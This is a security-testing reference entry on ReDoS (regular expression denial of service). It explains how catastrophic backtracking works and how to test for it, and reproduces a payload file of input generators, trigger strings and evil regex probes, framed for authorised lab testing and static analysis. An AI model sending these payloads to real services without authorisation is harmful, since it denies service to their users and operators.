<!-- status: done -->
## WEB-HUNT-50 · Regular Expression Denial of Service (ReDoS) {#web-hunt-50}

> **Source — OWASP-Hunting v1.0.2** · repo category `ReDoS` · group *Config & design*. Imported verbatim: description, attack vectors, testing approach and **all payload files** (payloads unmodified). [OWASP-Hunting]

> ⚠ **Lab / authorised use only — payloads here can modify data, execute code, or disrupt service.** Use non-destructive proofs; never run in production.

### In plain English [SRB]
A catastrophically backtracking regular expression hangs on a crafted input, burning CPU and denying service.

### Description
ReDoS exploits regular expressions that backtrack exponentially or polynomially on crafted input. A single request can pin a CPU core for seconds or minutes and, on single-threaded runtimes such as Node.js, block every other request. Typical causes are nested quantifiers, overlapping alternation and unbounded repetition followed by a failing suffix.

### Common Attack Vectors
- Validation patterns for email, URL, username, date and password fields
- WAF and routing rules, input sanitisers and Markdown/HTML parsers
- Server-side search, filtering and log-processing patterns
- User-supplied regular expressions (search, rule and filter features)
- Client-side validation in the browser (impacts only the user, but can be chained)
- Regexes inside dependencies (look at CVEs in npm, PyPI and RubyGems libraries)

### Testing Approach
Find the regex or the feature that uses one. Send increasing input lengths (for example 10, 20, 30, 40 repetitions) and measure response time; exponential growth is the signature. Always use a small cap and a unique request marker, and test only against systems you own because this class degrades availability. Use static analysers (`safe-regex`, `rxxr2`, `recheck`) on a regex in source you are allowed to read. Report the pattern, the input family and the measured time curve.

### References
- [OWASP: Regular expression Denial of Service - ReDoS](https://owasp.org/www-community/attacks/Regular_expression_Denial_of_Service_-_ReDoS)
- [OWASP Cheat Sheet: Denial of Service](https://cheatsheetseries.owasp.org/cheatsheets/Denial_of_Service_Cheat_Sheet.html)
- [CWE-1333: Inefficient Regular Expression Complexity](https://cwe.mitre.org/data/definitions/1333.html)

### Payload files — imported verbatim [OWASP-Hunting]

<details class="payloads"><summary><code>redos-payloads.txt</code> — 89 lines [OWASP-Hunting]</summary>

~~~~text
# ReDoS Payloads
# Input families. Increase the repetition count gradually and watch the response time; stop at the first clear slowdown.

# Generation commands (replace N with 10, 20, 25, 30, 35)
python3 -c "print('a'*N + '!')"
python3 -c "print('a'*N + '@')"
python3 -c "print('a'*N + 'b')"
python3 -c "print('x'*N + '\n')"
python3 -c "print('a@' + 'a.'*N + '!')"
python3 -c "print('1'*N + 'x')"
node -e "console.log('a'.repeat(N)+'!')"

# Nested quantifier pattern (a+)+ , (a*)* , (a|aa)+ , (a|a?)+ : trigger string
aaaaaaaaaaaaaaaaaaaaaaaaaaaa!
aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!
aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!

# Overlapping alternation (a|a)* , (a|ab)* , (x+x+)+y : trigger string
xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxz
ababababababababababababababababc

# Email validators with nested groups (for example ^([a-zA-Z0-9])(([\-.]|[_]+)?([a-zA-Z0-9]+))*(@){1}...)
aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa@
aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!@example.test
a-a-a-a-a-a-a-a-a-a-a-a-a-a-a-a-a-a-a-a-a-a-a-a!
a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a!
test@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.

# URL validators with nested repeating groups
http://aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.
http://a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.!
https://example.test/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!

# Whitespace and line-ending patterns (\s*\n? , \s+$ after a failed suffix)
                                                    x
a                                                   x
	a	a	a	a	a	a	a	a	a	a	a	a	a	a	a	a	a	a	a	!

# Trailing whitespace trim vulnerability (^\s+|\s+$ in older libraries)
x                                                                          .

# Quote/escape patterns ("(\\.|[^"])*" with an unterminated quote)
"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
"\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\
'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa

# HTML/Markdown patterns (unclosed tags, nested emphasis, repeated brackets)
<a <a <a <a <a <a <a <a <a <a <a <a <a <a <a <a <a <a <a <a <a <a <a <a
[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[
*_*_*_*_*_*_*_*_*_*_*_*_*_*_*_*_*_*_*_*_*_*_*_*_
<!--------------------------------------------------------------
<script <script <script <script <script <script <script <script

# Number / date / version patterns
11111111111111111111111111111111111111111111x
1.1.1.1.1.1.1.1.1.1.1.1.1.1.1.1.1.1.1.1.1.1.1.1.1.1.1.1.x
2021-01-01-01-01-01-01-01-01-01-01-01-01-01-01-01-01-01-x
1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,x

# Polynomial (quadratic) cases, such as .*.*= or \s*,\s* with many separators
=================================================================
,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,
                                                                    ,
a,a,a,a,a,a,a,a,a,a,a,a,a,a,a,a,a,a,a,a,a,a,a,a,a,a,a,a,a,a,a,a

# User-supplied regex probes (search or filter features that compile input as a pattern; use short inputs and a timeout)
(a+)+$
(a*)*$
(a|aa)+$
(a|a?)+$
(.*a){20}
^(([a-z])+.)+[A-Z]([a-z])+$
^(a+)+$
(x+x+)+y
(\w+\s?)*$

# Regex features that increase risk (look for these in source review)
# nested quantifiers: (a+)+  (a*)*  (a+)*  (a{1,})+
# alternation with overlap: (a|aa)+  (a|a?)+  (.|\s)*
# adjacent unbounded repeats: \d+\d+  .*.*  \s*\s*
# backreferences with a quantified group
# no anchors combined with a leading .*

# Static analysis commands
npx recheck "<regex>"
npx safe-regex "<regex>"
python3 -c "import re;print(re.compile(r'<regex>'))"
semgrep --config p/redos .
~~~~

</details>

### Sources
OWASP-Hunting v1.0.2 — repo category `ReDoS` (README + redos-payloads.txt), MIT-licensed.
